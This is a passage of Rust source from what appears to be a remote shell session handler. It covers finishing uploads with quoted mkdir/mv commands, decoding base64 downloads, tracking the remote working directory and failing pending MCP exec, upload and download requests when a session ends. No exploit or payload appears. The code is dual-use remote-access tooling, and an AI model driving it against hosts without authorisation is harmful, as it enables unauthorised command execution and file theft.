                                format!("mkdir -p {} && ", util::shell_quote(&parent))
                            };
                            format!(
                                "{}mv -f {} {}",
                                mkdir,
                                util::shell_quote(&temp_path),
                                util::shell_quote(&dest_path)
                            )
                        };
                        self.current_task = Some(TaskRun::Upload {
                            files,
                            remote_dir: remote_dir.clone(),
                            index,
                            stage: UploadStage::Finalize {
                                temp_path,
                                dest_path,
                                is_archive,
                                remote_dir: rdir,
                            },
                            mcp,
                            uploaded,
                            follow_up,
                            stream: None,
                        });
                        Some(cmd)
                    }
                    other => {
                        self.current_task = other;
                        None
                    }
                };
                if let Some(cmd) = finalize {
                    self.start_agent_job(
                        app,
                        &cmd,
                        b'S',
                        AgentPurpose::Collect,
                        Some(
                            Instant::now() + Duration::from_secs(app.options.timeout_short.max(1)),
                        ),
                    );
                    // Mark a special flag so the collect result continues upload.
                    if let Some(TaskRun::Upload { stage, .. }) = self.current_task.as_mut() {
                        // keep Finalize; on completion handle_task_agent_collect will advance.
                        let _ = stage;
                    }
                } else {
                    self.drive_tasks(app);
                    return;
                }
            }
            AgentPurpose::Collect => {
                if let Some(TaskRun::Upload {
                    files,
                    remote_dir,
                    index,
                    stage,
                    mcp,
                    mut uploaded,
                    follow_up,
                    ..
                }) = self.current_task.take()
                {
                    if let UploadStage::Finalize {
                        is_archive,
                        remote_dir: rdir,
                        ..
                    } = stage
                    {
                        // Archives extract into the remote dir itself.
                        if is_archive {
                            uploaded.push(rdir);
                        } else {
                            uploaded.push(format!(
                                "{}/{}",
                                remote_dir,
                                files
                                    .get(index)
                                    .map(|f| f.filename.clone())
                                    .unwrap_or_default()
                            ));
                        }
                        self.resume_upload(
                            app,
                            files,
                            remote_dir,
                            index + 1,
                            mcp,
                            uploaded,
                            follow_up,
                        );
                    } else {
                        self.current_task = Some(TaskRun::Upload {
                            files,
                            remote_dir,
                            index,
                            stage,
                            mcp,
                            uploaded,
                            follow_up,
                            stream: None,
                        });
                    }
                } else if let Some(TaskRun::ExecCollect { mcp }) = self.current_task.take() {
                    let mut combined = out;
                    if !err.is_empty() {
                        if !combined.is_empty() {
                            combined.push('\n');
                        }
                        combined.push_str(&err);
                    }
                    app.mcp_complete_exec(&mcp, Ok(combined));
                } else if let Some(TaskRun::Download {
                    dest,
                    open_after,
                    mcp,
                    items,
                    ..
                }) = self.current_task.take()
                {
                    self.finish_download(app, &out, &dest, open_after, mcp, &items);
                } else if let Some(TaskRun::ChangeCwd { path }) = self.current_task.take() {
                    self.apply_cwd_result(app, &out, &path);
                } else if let Some(TaskRun::Script) | Some(TaskRun::Spawn) =
                    self.current_task.take()
                {
                    if !out.is_empty() {
                        let mut s = std::io::stdout();
                        let _ = s.write_all(out.as_bytes());
                        let _ = s.write_all(b"\n");
                        let _ = s.flush();
                    }
                }
            }
        }
        self.drive_tasks(app);
    }

    fn apply_cwd_result(&mut self, app: &mut App, text: &str, path: &str) {
        let result = text.trim();
        if result.is_empty() {
            app.logger
                .error(&format!("Cannot change remote directory to: {}", path));
            return;
        }
        let absolute = match self.os {
            Some(Os::Windows) => result.contains(":\\") || result.starts_with("\\\\"),
            _ => result.starts_with('/'),
        };
        if absolute {
            self.cwd_cache = Some(result.to_string());
            app.logger
                .info(&format!("Remote directory changed to: {}", result));
        } else {
            app.logger
                .error(&format!("Cannot change remote directory to: {}", path));
        }
    }

    fn finish_download(
        &mut self,
        app: &mut App,
        base64_text: &str,
        dest: &Path,
        open_after: bool,
        mcp: Option<McpPending>,
        items: &[String],
    ) {
        let result = crate::transfer::download::extract_download(
            &app.options,
            base64_text,
            dest,
            self.os == Some(Os::Windows),
            items,
        );
        match result {
            Ok(files) => {
                if let Some(p) = mcp {
                    let list: Vec<String> = files.iter().map(|p| p.display().to_string()).collect();
                    app.mcp_complete_download(&p, Ok(list));
                } else {
                    for file in &files {
                        app.logger.info(&format!("Downloaded: {}", file.display()));
                    }
                }
                if open_after {
                    for file in files.iter().take(app.options.max_open_files) {
                        if let Err(e) = crate::transfer::open::open_item(file, false) {
                            app.logger.error(&format!("open failed: {e}"));
                        }
                    }
                }
            }
            Err(e) => {
                if let Some(p) = mcp {
                    app.mcp_complete_download(&p, Err(e.to_string()));
                } else {
                    app.logger.error(&format!("download failed: {e}"));
                }
            }
        }
    }

    /// Called by App when an MCP or module upload was prepared elsewhere.
    pub fn enqueue_prepared_upload(
        &mut self,
        files: Vec<UploadFile>,
        remote_dir: Option<String>,
        mcp: Option<McpPending>,
    ) {
        self.tasks.push_back(Task::UploadPrepared {
            files,
            remote_dir,
            follow_up: None,
            mcp,
        });
    }

    /// Clear the worker preparation flag once upload prep finishes.
    pub fn clear_upload_prep(&mut self) {
        self.preparing_upload = false;
    }

    /// Cleanly close the session.
    /// Complete every MCP pending attached to this session with an error
    /// (called when the session is killed so MCP clients never hang).
    pub fn fail_pending_mcp(&mut self, app: &mut App) {
        let mut execs: Vec<McpPending> = Vec::new();
        let mut uploads: Vec<McpPending> = Vec::new();
        let mut downloads: Vec<McpPending> = Vec::new();
        if let Some(run) = self.current_task.take() {
            match run {
                TaskRun::ExecCollect { mcp } => execs.push(mcp),
                TaskRun::Upload { mcp, .. } => uploads.extend(mcp),
                TaskRun::Download { mcp, .. } => downloads.extend(mcp),
                _ => {}
            }
        }
        let tasks: Vec<Task> = self.tasks.drain(..).collect();
        for task in tasks {
            match task {
                Task::ExecCollect { mcp, .. } => execs.push(mcp),
                Task::Upload { mcp, .. } => uploads.extend(mcp),
                Task::Download { mcp, .. } => downloads.extend(mcp),
                other => self.tasks.push_back(other),
            }
        }
        for p in execs {
            app.mcp_complete_exec(&p, Err("session was killed".to_string()));
        }
        for p in uploads {
            app.mcp_complete_upload(&p, Err("session was killed".to_string()));
        }
        for p in downloads {
            app.mcp_complete_download(&p, Err("session was killed".to_string()));
        }
    }

    pub fn shutdown(&mut self) {
        self.closed = true;
        self.socket.shutdown();
    }

    /// Send a raw command line for the menu `cd` handling.
    pub fn set_cwd(&mut self, path: String) {
        self.cwd_cache = Some(path);
    }
}

fn extract_between(buffer: &[u8], start: &str, end: &str) -> Option<Vec<u8>> {
    let start_bytes = start.as_bytes();
    let end_bytes = end.as_bytes();
    let start_pos = find_subslice(buffer, start_bytes)?;
    let after_start = start_pos + start_bytes.len();
    let end_rel = find_subslice(&buffer[after_start..], end_bytes)?;
    Some(buffer[after_start..after_start + end_rel].to_vec())
}

fn find_subslice(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    if needle.is_empty() || needle.len() > haystack.len() {
        return None;
    }
    haystack.windows(needle.len()).position(|w| w == needle)
}

/// Outcome of a pending shell op.
enum PendingOutcome {
    Text(String),
    Failed,
}

// Keep unused helper import warning-free on non-Windows builds.
#[allow(dead_code)]
fn _path_display(path: &Path) -> String {
    path.display().to_string()
}
